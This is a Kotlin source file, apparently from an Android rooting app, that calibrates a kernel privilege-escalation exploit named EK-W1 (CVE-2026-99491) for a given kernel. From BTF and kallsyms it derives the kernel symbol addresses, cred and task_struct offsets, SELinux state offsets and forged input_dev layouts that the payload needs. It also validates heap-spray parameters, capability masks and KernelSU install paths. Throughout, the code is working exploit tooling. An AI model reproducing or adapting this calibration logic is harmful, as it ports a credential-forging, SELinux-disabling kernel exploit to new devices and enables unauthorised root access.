package roro.stellar.yuehong.uhidroot.calib

/**
 * 9.353：把一台内核的 BTF + kallsyms 折成 EK-W1（CVE-2026-99491）payload 直接能吃的 profile JSON。
 *
 * 为什么需要它：payload 的 profile 是 105 个键的扁平 JSON，其中 8 个是符号地址、三十多个是结构体偏移、
 * 还有 cred 分配点的低 21 位与 cap 位图。这些值过去全部写死在 assets/payload/wacom/profile-6.6.json 里，
 * 只对 g554929766a0d 那一颗成立 —— 换一颗同族内核（比如 ga812a1946391）就得手工抄常量。
 * 标定页现在自己算：BTF 给结构体偏移，kallsyms 给符号地址，镜像里的 cap_last_cap 变量给 cap 位图，
 * prepare_creds 里的第一条 BL 给 cred 分配点。模板只提供键序、键名、引号风格和那些推不出来的东西
 * （uhid oracle 槽位、spray 参数、包名/路径等）。
 *
 * 三条纪律：
 *   1. 只改模板里已经存在的键，绝不新增键（payload 的 profile_validate 对未知键沉默，
 *      但缺一个已知键就直接 missing profile key 退出）。
 *   2. 推不出来的值保留模板原值并写 note —— 不猜。
 *   3. 出厂前跑一遍 [validate]，把 payload 侧 profile_validate 的硬条件在 App 里先过一遍，
 *      这样「标定成功但一跑就被拒」不会发生。
 */
internal object WacomCalib {

    /** 结果：[json] 是可直接下发的 profile，[problems] 非空即不合格。 */
    data class Built(
        val json: String,
        val derived: Int,
        val problems: List<String>,
        val notes: List<String>,
    ) {
        val ok: Boolean get() = problems.isEmpty()
    }

    /** profile 的 sym_* 键 ←→ kallsyms 里的名字（第一个命中即用）。 */
    private val SYM_KEYS: Map<String, List<String>> = linkedMapOf(
        "sym_uhid_worker" to listOf("uhid_device_add_worker", "uhid_add_worker"),
        "sym_inject_event" to listOf("input_inject_event"),
        "sym_selinux_state" to listOf("selinux_state"),
        "sym_init_cred" to listOf("init_cred"),
        "sym_per_cpu_offset" to listOf("__per_cpu_offset"),
        "sym_runqueues" to listOf("runqueues"),
        "sym_input_dev_list" to listOf("input_dev_list"),
        // 6.1/6.6 只有 input_handle_event；6.12/6.18 另有两个 *_events_default 变体。
        "sym_ihe_default" to listOf("input_handle_events_default", "input_handle_event_default", "input_handle_event"),
    )

    /** cred 分配点的目标函数：prepare_creds 里 BL 到其中任意一个，返回地址就定了 site。 */
    private val ALLOC_SYMS = listOf(
        "kmem_cache_alloc",
        "kmem_cache_alloc_noprof",
        "kmem_cache_zalloc",
        "kmem_cache_alloc_trace",
        "kmem_cache_alloc_trace_noprof",
        "__kmem_cache_alloc_node",
    )

    /** JSON 里引号的字面量，避开各层转义地狱。 */
    private val Q: String = 34.toChar().toString()

    /** 只放行 json 字符串里安全可见的字符：release 串、label 这类值都来自内核镜像，不能带引号反斜杠。 */
    private fun printable(v: String): String = v.filter {
        it.isLetterOrDigit() || it == 46.toChar() || it == 45.toChar() || it == 95.toChar() ||
            it == 43.toChar() || it == 32.toChar() || it == 58.toChar() || it == 47.toChar() ||
            it == 40.toChar() || it == 41.toChar() || it == 64.toChar() || it == 94.toChar()
    }

    internal data class AnchorLayoutResult(
        val offsets: Map<String, Long>,
        val problems: List<String>,
        val notes: List<String>,
    )

    /** Repack payload-owned anchor regions around BTF-derived target structure sizes. */
    internal fun fitAnchorLayout(
        preferred: Map<String, Long>,
        inputHandleSize: Long,
        inputHandlerEventOffset: Long,
        inputDevSize: Long,
        credBytes: Long,
        inputBufferDataOffset: Long,
    ): AnchorLayoutResult {
        val problems = ArrayList<String>()
        val notes = ArrayList<String>()
        fun validSize(name: String, value: Long): Long {
            if (value <= 0L) {
                problems.add(name + " must be positive (got " + value + ")")
                return 1L
            }
            return value
        }
        val handleSize = validSize("input_handle_size", inputHandleSize)
        if (inputHandlerEventOffset < 0L || inputHandlerEventOffset > 4088L) {
            problems.add("input_handler_event_off does not fit the 4096 B anchor")
        }
        val handlerSize = if (inputHandlerEventOffset in 0L..4088L) {
            maxOf(8L, inputHandlerEventOffset + 8L)
        } else 4097L
        val devSize = validSize("input_dev_size", inputDevSize)
        val fakeSize = validSize("cred_bytes", credBytes)
        if (inputBufferDataOffset < 0L) problems.add("uhid_input_buf_data_off must be non-negative")

        data class Region(val key: String, val start: Long, val end: Long)
        data class Spec(val key: String, val size: Long, val fakeAligned: Boolean = false)
        val specs = listOf(
            Spec("c_off_h", handleSize),
            Spec("c_off_p", handlerSize),
            Spec("c_off_d", devSize),
            Spec("c_off_e", 16L),
            Spec("c_off_scratch", 8L),
            Spec("c_off_fake", fakeSize, fakeAligned = true),
        )
        val placed = ArrayList<Region>()
        val offsets = LinkedHashMap<String, Long>()
        fun align8(value: Long): Long =
            if (value % 8L == 0L) value else value + (8L - value % 8L)
        fun alignFake(value: Long): Long {
            val remainder = Math.floorMod(inputBufferDataOffset + value, 8L)
            return value + ((8L - remainder) % 8L)
        }

        for (spec in specs) {
            val original = preferred[spec.key]
            if (original == null) {
                problems.add("template is missing " + spec.key)
                continue
            }
            var candidate: Long = requireNotNull(original)
            if (candidate < 0L) {
                problems.add(spec.key + " must be non-negative")
                candidate = 0L
            }
            candidate = if (spec.fakeAligned) alignFake(candidate) else align8(candidate)
            val causes = LinkedHashSet<String>()
            var attempts = 0
            while (attempts++ <= specs.size) {
                if (candidate > Long.MAX_VALUE - spec.size) break
                val end = candidate + spec.size
                val collisions = placed.filter { candidate < it.end && it.start < end }
                if (collisions.isEmpty()) break
                collisions.forEach { causes.add(it.key) }
                val after = collisions.maxOf { it.end }
                candidate = if (spec.fakeAligned) alignFake(after) else align8(after)
            }
            if (candidate > Long.MAX_VALUE - spec.size || candidate + spec.size > 4096L) {
                problems.add(spec.key + " cannot fit its " + spec.size + " B region in the 4096 B anchor")
                offsets[spec.key] = candidate
                continue
            }
            val end = candidate + spec.size
            val remaining = placed.filter { candidate < it.end && it.start < end }
            if (remaining.isNotEmpty()) {
                problems.add(spec.key + " still overlaps " + remaining.joinToString(", ") { it.key })
            }
            offsets[spec.key] = candidate
            placed.add(Region(spec.key, candidate, end))
            if (candidate != original) {
                val reason = if (causes.isEmpty()) "" else " to clear " + causes.joinToString(", ")
                notes.add(spec.key + " moved from " + original + " to " + candidate + reason)
            }
        }
        return AnchorLayoutResult(offsets, problems.distinct(), notes.distinct())
    }

    internal fun templateMatchesKernel(templateRelease: String?, kernelRelease: String): Boolean =
        !kernelRelease.isBlank() && templateRelease == kernelRelease

    /**
     * 组 profile。
     *
     * @param template exact-release profile or generic schema seed; unconfirmed target fields fail closed even for matching release text
     * @param release  boot 里读到的内核版本串（payload 用 uname() 全串比较，必须一模一样）
     * @param image    kernel 段的原始字节（file_off = va - relativeBase）
     * @param symbols  kallsyms 结果（名字 -> 绝对地址）
     * @param btf      镜像内嵌 BTF；null 时结构体偏移无从推导，直接不合格
     * @param credSiteOverride 高级面板手填的 cred 分配点低 21 位，非 0 时优先
     */
    fun build(
        template: String,
        release: String,
        pageSize: Int,
        image: ByteArray,
        relativeBase: Long,
        symbols: Map<String, Long>,
        btf: Btf?,
        credSiteOverride: Int = 0,
        /* 本项目的 tool 以 CVE99491_SPRAY_UDP=1 运行：几何规则是 spray_len + 48 >= input_dev_size。 */
        udpSpray: Boolean = true,
    ): Built {
        val parsed = entries(template)
        if (parsed.isEmpty()) {
            return Built(template, 0, listOf("template is not a flat JSON object"), emptyList())
        }
        val problems = ArrayList<String>()
        val notes = ArrayList<String>()
        val old = LinkedHashMap<String, String>()
        for (e in parsed) if (!old.containsKey(e.key)) old[e.key] = e.token
        val next = LinkedHashMap<String, String>()
        val templateRelease = old["release"]?.let { unquote(it) }
        fun keepTemplate(key: String, reason: String) {
            // Release text is diagnostic only. A missing target field is never evidence.
            val match = if (templateMatchesKernel(templateRelease, release)) "same release" else "different release"
            problems.add("$reason; refusing unconfirmed template field $key ($match)")
        }

        fun put(key: String, token: String) {
            if (!old.containsKey(key)) {
                problems.add("template is missing key " + key)
                return
            }
            next[key] = token
        }

        fun putNum(key: String, v: Long) = put(key, v.toString())

        fun putStr(key: String, v: String) = put(key, Q + printable(v) + Q)

        fun putHex(key: String, v: Long) = put(key, Q + "0x" + java.lang.Long.toHexString(v) + Q)

        // ---- 与内核无关的身份字段 ----------------------------------------------
        putNum("format", 1)
        putStr("arch", "arm64")
        putNum("page_size", pageSize.toLong())
        if (release.isBlank() || release == "?") {
            problems.add("kernel release string is empty; the payload compares uname() exactly")
        } else {
            putStr("release", release)
            putStr("label", "in-app " + release.take(64))
            if (templateRelease != null && templateRelease != release) {
                notes.add(
                    "kcfi_handle_events / kcfi_handler_event are inherited from the template; " +
                        "verify them against the new kernel if indirect calls are rejected",
                )
            }
        }

        // ---- 符号地址：kallsyms ------------------------------------------------
        for ((key, names) in SYM_KEYS) {
            var addr = 0L
            for (n in names) {
                val v = symbols[n] ?: 0L
                if (v != 0L) {
                    addr = v
                    break
                }
            }
            if (addr == 0L) {
                problems.add("symbol " + names[0] + " not in kallsyms (needed for " + key + ")")
            } else {
                putHex(key, addr)
            }
        }

        // ---- 结构体偏移：BTF ---------------------------------------------------
        if (btf == null) {
            problems.add("this image carries no BTF: struct offsets cannot be derived")
        } else {
            fun size(struct: String, key: String) {
                val v = btf.sizeOf(struct)
                if (v == null) problems.add("BTF has no struct " + struct + " (needed for " + key + ")")
                else putNum(key, v.toLong())
            }

            fun off(struct: String, member: String, key: String) {
                val v = btf.memberOffset(struct, member)
                if (v == null) problems.add("BTF " + struct + "." + member + " missing (needed for " + key + ")")
                else putNum(key, v.toLong())
            }

            /** 老内核可能连这个成员都没有（比如 6.6 加了 inhibited），缺了就保留模板值。 */
            /** 6.12 起部分成员改名（events -> handle_events），两个名字都认，都没有才退回模板值。 */
            fun aliasSoft(struct: String, a: String, b: String, key: String) {
                val v = btf.memberOffset(struct, a) ?: btf.memberOffset(struct, b)
                if (v == null) keepTemplate(key, "BTF " + struct + "." + a + "/" + b + " missing")
                else putNum(key, v.toLong())
            }

            fun offSoft(struct: String, member: String, key: String) {
                val v = btf.memberOffset(struct, member)
                if (v == null) keepTemplate(key, "BTF " + struct + "." + member + " missing")
                else putNum(key, v.toLong())
            }

            size("cred", "cred_req")
            size("cred", "cred_bytes")
            off("cred", "uid", "cred_uid_off")
            off("cred", "euid", "cred_euid_off")
            off("cred", "securebits", "cred_securebits_off")
            off("cred", "cap_permitted", "cred_cap_permitted_off")
            off("cred", "cap_effective", "cred_cap_effective_off")
            off("cred", "cap_bset", "cred_cap_bset_off")
            off("cred", "security", "cred_security_off")
            off("cred", "user", "cred_user_off")
            off("cred", "user_ns", "cred_user_ns_off")
            off("cred", "rcu", "cred_rcu_off")
            // 6.13 changed struct rcu_head to struct callback_head; the header type is what the
            // kernel actually embeds, so look for both names before falling back.
            val rcu = btf.sizeOf("rcu_head") ?: btf.sizeOf("callback_head")
            if (rcu != null) putNum("cred_rcu_size", rcu.toLong())
            else keepTemplate("cred_rcu_size", "BTF has no rcu_head/callback_head")

            off("task_struct", "cred", "ts_off_cred")
            off("task_struct", "real_cred", "ts_off_real_cred")
            off("task_struct", "comm", "ts_off_comm")
            off("rq", "curr", "rq_off_curr")
            off("rq", "idle", "rq_off_idle")

            size("input_dev", "input_dev_size")
            off("input_dev", "evbit", "input_dev_evbit_off")
            off("input_dev", "swbit", "input_dev_swbit_off")
            off("input_dev", "grab", "input_dev_grab_off")
            off("input_dev", "event_lock", "input_dev_event_lock_off")
            off("input_dev", "num_vals", "input_dev_num_vals_off")
            off("input_dev", "max_vals", "input_dev_max_vals_off")
            off("input_dev", "vals", "input_dev_vals_off")
            off("input_dev", "absbit", "input_dev_absbit_off")
            off("input_dev", "absinfo", "input_dev_absinfo_off")
            offSoft("input_dev", "event", "input_dev_event_off")
            // 内核里叫 h_list（list_head），个别构建裁成 hlist，两种名字都认。
            val hl = btf.memberOffset("input_dev", "h_list") ?: btf.memberOffset("input_dev", "hlist")
            if (hl == null) problems.add("BTF input_dev.h_list missing (needed for input_dev_hlist_off)")
            else putNum("input_dev_hlist_off", hl.toLong())
            offSoft("input_dev", "inhibited", "input_dev_inhibited_off")
            off("input_dev", "id", "input_dev_id_off")
            off("input_dev", "node", "input_dev_node_off")

            // ---- selinux_state 头 4 字节：enforcing / initialized 的真正字节偏移 ------
            // 旧版从模板继承（enforcing=0 / initialized=1）；6.1 有 checkreqprot，
            // initialized 落在 2，继承值就会指错成员。
            offSoft("selinux_state", "enforcing", "selinux_enforcing_off")
            offSoft("selinux_state", "initialized", "selinux_initialized_off")

            // ---- uhid UAPI 缓冲：input_buf 起点按结构布局走，不是常量 ------------------
            // 实测（6.6.118 / 6.1.157 一致）：offsetof(uhid_device, input_buf) = 80，
            // data_off = +6，serial_read_base = +8。
            val inputBuf = btf.memberOffset("uhid_device", "input_buf")
            if (inputBuf != null) {
                putNum("uhid_input_buf_data_off", (inputBuf + 6).toLong())
                putNum("uhid_serial_read_base_off", (inputBuf + 8).toLong())
            } else {
                /* 这两项是"同 UAPI 但结构布局随代次漂移"的字段：
                 * 6.6 系 input_buf=80 → 86/88；6.18 系 input_buf=72 → 78/80。
                 * 若 BTF 里没有该成员，沿用模板值会在换代内核上静默失配，必须报错而不是记一笔 note。 */
                problems.add("BTF uhid_device.input_buf missing; cannot derive uhid_input_buf_data_off (template value may be from another kernel generation)")
            }

            size("input_absinfo", "absinfo_size")
            size("input_handle", "input_handle_size")
            off("input_handle", "dev", "input_handle_dev_off")
            off("input_handle", "handler", "input_handle_handler_off")
            // 6.12 renamed input_handle.events to handle_events (see upstream adapt.py).
            aliasSoft("input_handle", "events", "handle_events", "input_handle_events_off")
            offSoft("input_handler", "event", "input_handler_event_off")

            // ---- uhid_device 的几何：以前这一组是 6.6 模板里的常量，从不重算 ----
            // 9.419：泄漏/写入全落在 struct uhid_device 的成员偏移上，必须按本机 BTF 推：
            //   uhid_waitq_self      = offsetof(uhid_device, waitq) + offsetof(wait_queue_head, head)
            //                          （init_waitqueue_head() 让 head.next/prev 自指，泄漏到的 32 位
            //                            正好是 base + 这个偏移，所以它是整条链的定锚点）
            //   uhid_outq_off        = 类型为 struct uhid_event * 的那个成员的偏移（disarm 写 8 个零 = 置 NULL）
            //   uhid_waitq_head_off  = outq 前一格（payload 在这里写 p0 的低 32 位，和 pchain_read64 的 -2 同源）
            //   uhid_worker_off      = 内嵌 struct work_struct 的偏移
            //   uhid_worker_func_off = uhid_worker_off + offsetof(work_struct, func)（泄漏到的函数指针 = uhid_worker）
            val ud = btf.struct("uhid_device")
            if (ud == null) {
                for (key in UHID_KEYS) keepTemplate(key, "BTF has no struct uhid_device")
            } else {
                val waitq = ud.members.firstOrNull { m ->
                    val t = btf.strip(m.typeId)
                    t != null && t.kind == 4 && t.name == "wait_queue_head"
                } ?: ud.members.firstOrNull { it.name == "waitq" }
                val headOff = btf.memberOffset("wait_queue_head", "head")
                if (waitq != null && headOff != null) {
                    putNum("uhid_waitq_self", (waitq.byteOffset + headOff).toLong())
                } else {
                    keepTemplate("uhid_waitq_self", "uhid_device.waitq / wait_queue_head.head not in BTF")
                }

                val outq = ud.members.firstOrNull { btf.pointedName(it.typeId) == "uhid_event" }
                    ?: ud.members.firstOrNull { it.name == "outq" }
                if (outq != null) {
                    putNum("uhid_outq_off", outq.byteOffset.toLong())
                    putNum("uhid_waitq_head_off", (outq.byteOffset - 4).toLong())
                } else {
                    keepTemplate("uhid_outq_off", "uhid_device has no struct uhid_event * member")
                    keepTemplate("uhid_waitq_head_off", "uhid_device has no struct uhid_event * member")
                }

                val worker = ud.members.firstOrNull { m ->
                    val t = btf.strip(m.typeId)
                    t != null && t.kind == 4 && t.name == "work_struct"
                } ?: ud.members.firstOrNull { it.name == "worker" }
                if (worker != null) {
                    putNum("uhid_worker_off", worker.byteOffset.toLong())
                    val funcOff = btf.memberOffset("work_struct", "func")
                    if (funcOff != null) {
                        putNum("uhid_worker_func_off", (worker.byteOffset + funcOff).toLong())
                    } else {
                        keepTemplate("uhid_worker_func_off", "work_struct.func not in BTF")
                    }
                } else {
                    keepTemplate("uhid_worker_off", "uhid_device has no struct work_struct member")
                    keepTemplate("uhid_worker_func_off", "uhid_device has no struct work_struct member")
                }

                // 重算出来的值与模板不一样时，必须明说（这正是 6.12 那条自我检查的由来）。
                for (k in UHID_KEYS) {
                    val a = old[k]?.let { numOf(it) } ?: continue
                    val b = next[k]?.let { numOf(it) } ?: continue
                    if (a != b) {
                        notes.add("recomputed " + k + " = " + b + " (template " +
                            (templateRelease ?: "?") + " said " + a + ")")
                    }
                }
            }
        }

        // ---- 符号基址约定自检 --------------------------------------------------
        // 镜像里的 kallsyms 是以 relativeBase 为基的；模板可能用另一套基址（差 0x07800000），
        // 混用不会报任何错但会系统性偏移。落值后立刻验证每个 sym_* 都落在镜像窗口内。
        val winLo = relativeBase - 0x2000000L
        val winHi = relativeBase + image.size + 0x2000000L
        for ((k, tok) in next) {
            if (!k.startsWith("sym_")) continue
            val v = numOf(tok) ?: continue
            if (v < winLo || v > winHi) {
                problems.add(
                    k + " = 0x" + java.lang.Long.toHexString(v) + " falls outside the kernel image window" +
                        " (base 0x" + java.lang.Long.toHexString(relativeBase) + "): relative-base convention mismatch",
                )
            }
        }

        // ---- cap 位图：内核里的 cap_last_cap 变量就是答案（不是编译期常量表） -----
        val capVa = symbols["cap_last_cap"] ?: 0L
        if (capVa == 0L) {
            problems.add("symbol cap_last_cap not in kallsyms")
        } else {
            val fo = capVa - relativeBase
            val n = if (fo >= 0 && fo + 4 <= image.size) image.u32le(fo.toInt()) else -1
            if (n < 1 || n > 62) {
                problems.add("cap_last_cap at 0x" + java.lang.Long.toHexString(capVa) + " reads " + n + ", expected 1..62")
            } else {
                putNum("cap_last_cap", n.toLong())
                putNum("cap_full_mask", (1L shl (n + 1)) - 1)
            }
        }

        // ---- cred 分配点：prepare_creds 里第一条 BL -> kmem_cache_alloc*，取 pc+4 低 21 位 ---
        val site = if (credSiteOverride != 0) credSiteOverride else credAllocSite(image, relativeBase, symbols)
        if (site == 0) {
            // ThinLTO 把 cred_jar 的 slab 分配内联进 prepare_creds 时，函数里没有 BL 形状可言。
            // 这不是致命错误：oracle 关掉，链路退到确定性回收（6.6 真机每次也是这条路）。
            putNum("cred_site_low21", 0L)
            notes.add("cred alloc site not found (slab path inlined); the kmem oracle stays off and the chain falls back to deterministic reclaim")
        } else {
            putNum("cred_site_low21", site.toLong())
            if (credSiteOverride != 0) notes.add("cred_site_low21 taken from the advanced field")
        }

        // Payload-owned offsets are not kernel structure offsets. Preserve preferred positions,
        // but repack them when BTF-derived object sizes collide.
        fun profileNum(key: String): Long? = (next[key] ?: old[key])?.let { numOf(it) }
        val preferred = listOf("c_off_h", "c_off_p", "c_off_d", "c_off_e", "c_off_scratch", "c_off_fake")
            .mapNotNull { key -> profileNum(key)?.let { key to it } }.toMap(LinkedHashMap())
        val layout = fitAnchorLayout(
            preferred = preferred,
            inputHandleSize = profileNum("input_handle_size") ?: 0L,
            inputHandlerEventOffset = profileNum("input_handler_event_off") ?: 0L,
            inputDevSize = profileNum("input_dev_size") ?: 0L,
            credBytes = profileNum("cred_bytes") ?: 0L,
            inputBufferDataOffset = profileNum("uhid_input_buf_data_off") ?: 0L,
        )
        problems.addAll(layout.problems)
        notes.addAll(layout.notes)
        for ((key, value) in layout.offsets) {
            if (profileNum(key) != value) putNum(key, value)
        }

        /* tool 的配置档校验要求存在 verified 键（缺失会 rc=2："missing profile key: verified"），
         * 它只是"曾在一台真机上跑通"的记录，不参与本 App 的逻辑，也不在界面显示。 */
        next["verified"] = "0"
        val json = render(template, next)
        // 报告「用镜像算出来并写回去的键数」。同一颗内核常常与模板逐字一致，
        // 那也是 60 来个键都重新验过一遍，不能显示成 1。
        val derived = next.size
        var changed = 0
        for ((k, v) in next) if (old[k] != v) changed++
        val merged = ArrayList<String>(problems)
        merged.addAll(validate(json, udpSpray))
        if (changed < derived) notes.add("" + changed + " of " + derived + " keys differ from the template")
        return Built(json, derived, merged.distinct(), notes.distinct())
    }

    /** 9.419：这几个键必须按本机 BTF 重算，不能继续吃模板值。 */
    private val UHID_KEYS = listOf(
        "uhid_waitq_self",
        "uhid_waitq_head_off",
        "uhid_outq_off",
        "uhid_worker_off",
        "uhid_worker_func_off",
    )

    /** payload 的 profile_validate 会为这些字符串逐个报 missing profile key。 */
    private val REQUIRED_STRINGS = listOf(
        "cve",
        "ksu_manager",
        "ksu_manager_apk_root",
        "ksu_workdir",
        "ksu_module_name",
        "ksu_ksud_name",
        "ksu_ksud_path",
        "ksu_ksu_bin_dir",
        "ksu_modules_dir",
        "ksu_lib_subpath",
        "ksu_lib_subpath_v8a",
    )

    /**
     * 与 payload 的 `profile_validate` 等价的硬条件。
     *
     * 那边是 C 里的 if 链，任何一条不过都只打一行 `invalid profile key` 就把 uid=0 子进程退掉；
     * 这里提前跑一遍，标定页就能直接说「合格 / 不合格 + 哪一条」。
     */
    fun validate(json: String, udpSpray: Boolean = false): List<String> {
        val parsed = entries(json)
        if (parsed.isEmpty()) return listOf("profile is not a flat JSON object")
        val m = LinkedHashMap<String, String>()
        for (e in parsed) if (!m.containsKey(e.key)) m[e.key] = e.token
        val p = ArrayList<String>()

        fun num(key: String): Long? = m[key]?.let { numOf(it) }

        fun need(key: String): Long {
            val v = num(key)
            if (v == null) p.add("missing or non-numeric: " + key)
            return v ?: 0L
        }

        fun text(key: String): String {
            val v = unquote(m[key] ?: "").trim()
            if (v.isEmpty()) p.add("missing string: " + key)
            return v
        }

        fun inRange(key: String, v: Long, lo: Long, hi: Long) {
            if (v < lo || v > hi) p.add(key + " must be " + lo + ".." + hi + " (got " + v + ")")
        }

        /** 字段必须整块落在 [limit] 之内（越界就是写到别人头上）。 */
        fun fits(key: String, width: Long, limit: Long) {
            val v = need(key)
            if (v < 0 || v + width > limit) {
                p.add(key + " does not fit: offset " + v + " + width " + width + " > " + limit)
            }
        }

        if (need("format") != 1L) p.add("format must be 1")
        val arch = text("arch")
        if (arch.isNotEmpty() && arch != "arm64" && arch != "aarch64") p.add("arch must be arm64 or aarch64")
        inRange("page_size", need("page_size"), 4096, 65536)
        text("release")

        // cred：每个字段都得落在 cred 里面
        val credBytes = need("cred_bytes")
        inRange("cred_bytes", credBytes, 1, 256)
        fits("cred_uid_off", 4, credBytes)
        fits("cred_euid_off", 4, credBytes)
        fits("cred_securebits_off", 4, credBytes)
        fits("cred_cap_permitted_off", 8, credBytes)
        fits("cred_cap_effective_off", 8, credBytes)
        fits("cred_cap_bset_off", 8, credBytes)
        fits("cred_security_off", 8, credBytes)
        fits("cred_user_off", 8, credBytes)
        fits("cred_user_ns_off", 8, credBytes)
        fits("cred_rcu_off", need("cred_rcu_size"), credBytes)

        // 三块伪造区都在 4096 B 的 anchor 里
        val devSize = need("input_dev_size")
        if (need("c_off_d") + devSize > 4096) p.add("c_off_d + input_dev_size runs past the 4096 B anchor")
        if (need("c_off_e") + 16 > 4096) p.add("c_off_e + input_handle runs past the 4096 B anchor")
        if (need("c_off_fake") + credBytes > 4096) p.add("c_off_fake + cred_bytes runs past the 4096 B anchor")

        // anchor 页内各区域必须互不重叠。
        // 旧版只验"各自不越 4096"：本机模板 c_off_d + input_dev_size 正好等于 c_off_e（余量 0），
        // 任何 input_dev_size 变大的内核都会静默把伪造 input_dev 压到 e 区上。
        run {
            val hOff = need("c_off_h")
            val pOff = need("c_off_p")
            val dOff = need("c_off_d")
            val eOff = need("c_off_e")
            val sOff = need("c_off_scratch")
            val fOff = need("c_off_fake")
            val regions = listOf(
                Triple("c_off_h", hOff, hOff + need("input_handle_size")),
                Triple("c_off_p", pOff, dOff),
                Triple("c_off_d", dOff, dOff + devSize),
                Triple("c_off_e", eOff, eOff + 16),
                Triple("c_off_scratch", sOff, fOff),
                Triple("c_off_fake", fOff, fOff + credBytes),
            )
            for (i in regions.indices) {
                for (j in i + 1 until regions.size) {
                    val a = regions[i]
                    val b = regions[j]
                    if (a.second < b.third && b.second < a.third) {
                        p.add(a.first + " region overlaps " + b.first + " region")
                    }
                }
            }
        }

        // input_dev / input_handle 各字段宽度
        fits("input_dev_evbit_off", 8, devSize)
        fits("input_dev_swbit_off", 8, devSize)
        fits("input_dev_grab_off", 8, devSize)
        fits("input_dev_event_lock_off", 4, devSize)
        fits("input_dev_num_vals_off", 4, devSize)
        fits("input_dev_max_vals_off", 4, devSize)
        fits("input_dev_vals_off", 8, devSize)
        fits("input_dev_absbit_off", 8, devSize)
        fits("input_dev_absinfo_off", 8, devSize)
        fits("input_dev_event_off", 8, devSize)
        fits("input_dev_hlist_off", 16, devSize)
        fits("input_dev_inhibited_off", 1, devSize)
        fits("input_dev_id_off", 8, devSize)
        fits("input_dev_node_off", 16, devSize)
        /* 审计发现这三键从未被 validate 命名：用户导入档带错值仍会被判"合格"，
         * 失败现场无法归因。这里补上范围检查。 */
        /* selinux_restore_value 是位掩码语义（内置档为 256），这里只校验存在且为合法无符号 32 位 */
        inRange("selinux_restore_value", need("selinux_restore_value"), 0, 0xFFFF_FFFFL)
        inRange("kcfi_handle_events", need("kcfi_handle_events"), 0, 0xFFFF_FFFFL)
        inRange("kcfi_handler_event", need("kcfi_handler_event"), 0, 0xFFFF_FFFFL)
        val hSize = need("input_handle_size")
        fits("input_handle_dev_off", 8, hSize)
        fits("input_handle_handler_off", 8, hSize)
        fits("input_handle_events_off", 8, hSize)

        // selinux_state 头 4 字节：enforcing / initialized 的字节偏移
        val enf = need("selinux_enforcing_off")
        val ini = need("selinux_initialized_off")
        if (enf < 0 || enf > ini || ini >= 4) p.add("selinux enforcing/initialized offsets look wrong")

        // cap 位图必须与 cap_last_cap 自洽
        val last = need("cap_last_cap")
        inRange("cap_last_cap", last, 1, 62)
        val mask = need("cap_full_mask")
        if (last >= 1 && last <= 62 && mask != (1L shl (last.toInt() + 1)) - 1) {
            p.add("cap_full_mask must be (1 << (cap_last_cap + 1)) - 1")
        }

        // uhid oracle 的槽位下标按 4 字节步进
        val waitq = need("uhid_waitq_self")
        val serial = need("uhid_serial_read_base_off")
        if (serial > waitq) p.add("uhid_serial_read_base_off is past uhid_waitq_self")
        else if ((waitq - serial) % 4L != 0L) p.add("uhid_waitq_self - uhid_serial_read_base_off must be a multiple of 4")
        val workerOff = need("uhid_worker_off")
        val workerFunc = need("uhid_worker_func_off")
        if (workerFunc < workerOff || workerFunc < serial) p.add("uhid_worker_func_off sits before its anchors")
        else if ((workerFunc - serial) % 4L != 0L) p.add("uhid_worker_func_off - uhid_serial_read_base_off must be a multiple of 4")

        // 9.419：几何关系（与模板无关，重算后必须仍成立）
        val outqOff = need("uhid_outq_off")
        val headOff = need("uhid_waitq_head_off")
        if (outqOff - headOff != 4L) {
            p.add("uhid_waitq_head_off must be uhid_outq_off - 4 (got " + headOff + " vs " + outqOff + ")")
        }
        if (waitq >= headOff) p.add("uhid_waitq_self must sit before uhid_waitq_head_off")
        val wgap = workerFunc - workerOff
        if (wgap < 8L || wgap > 96L) {
            p.add("uhid_worker_func_off must sit 8..96 bytes past uhid_worker_off (got " + wgap + ")")
        }

        // spray 预算
        inRange("spray_pairs", need("spray_pairs"), 1, 64)
        val sprayLen = need("spray_len")
        inRange("spray_len", sprayLen, 256, 65_536)
        inRange("input_dev_size", devSize, 1, 4_096)
        if (udpSpray) {
            /* UDP 模式：payload 把 spray_len 当作 UDP 包长，48 字节头之后才放 input_dev。 */
            if (sprayLen + 48 < devSize) p.add("spray_len + 48 must be at least input_dev_size (UDP spray)")
        } else if (sprayLen < devSize) {
            p.add("spray_len must be at least input_dev_size")
        }
        val skb = need("spray_skb_req")
        if (skb != 0L && (skb < sprayLen || skb > 8192)) p.add("spray_skb_req must be 0, or between spray_len and 8192")
        inRange("spray_burst_min", need("spray_burst_min"), 32, 65536)
        inRange("spray_burst_step", need("spray_burst_step"), 8, 4096)
        inRange("spray_wait_ms", need("spray_wait_ms"), 0, 5000)
        inRange("spray_hold_wait_ms", need("spray_hold_wait_ms"), 0, 10000)
        inRange("spray_fill", need("spray_fill"), 1, 4096)
        inRange("spray_trigger_rounds", need("spray_trigger_rounds"), 1, 16)
        inRange("spray_respray_rounds", need("spray_respray_rounds"), 1, 64)
        inRange("spray_cpu", need("spray_cpu"), 0, 63)

        // SELinux 域：payload 直接把它丢给 setcon
        val dom = text("selinux_shell_domain")
        if (dom.isNotEmpty()) {
            val body = if (dom.length > 7) dom.substring(4, dom.length - 3) else ""
            val okDomain = dom.length >= 8 && dom.startsWith("u:r:") && dom.endsWith(":s0") &&
                body.all { it.isLetterOrDigit() || it == 46.toChar() || it == 95.toChar() }
            if (!okDomain) p.add("selinux_shell_domain must look like u:r:<name>:s0")
        }

        // binder 取包名：三个 txn 号要么全给，要么全不给
        val lib = unquote(m["pm_binder_lib"] ?: "").trim()
        val svc = unquote(m["pm_service"] ?: "").trim()
        val iface = unquote(m["pm_interface"] ?: "").trim()
        val txnApp = num("pm_txn_get_application_info") ?: 0L
        val txnPkg = num("pm_txn_get_package_info") ?: 0L
        val pmUser = num("pm_user_id") ?: 0L
        if (lib.isNotEmpty() || svc.isNotEmpty() || iface.isNotEmpty() || txnApp != 0L || txnPkg != 0L) {
            if (lib.isEmpty() || svc.isEmpty() || iface.isEmpty()) {
                p.add("pm_binder_lib / pm_service / pm_interface must all be set")
            }
            if (txnApp < 1 || txnApp > 0xffff) p.add("pm_txn_get_application_info must be 1..65535")
            if (txnPkg < 1 || txnPkg > 0xffff) p.add("pm_txn_get_package_info must be 1..65535")
            if (pmUser < 0 || pmUser > 999) p.add("pm_user_id must be 0..999")
        }

        // 符号地址是 payload 直接用的绝对地址，缺一个都跑不到 slide
        for (k in SYM_KEYS.keys) {
            if ((num(k) ?: 0L) == 0L) p.add("symbol address missing: " + k)
        }
        for (k in REQUIRED_STRINGS) text(k)

        return p.distinct()
    }

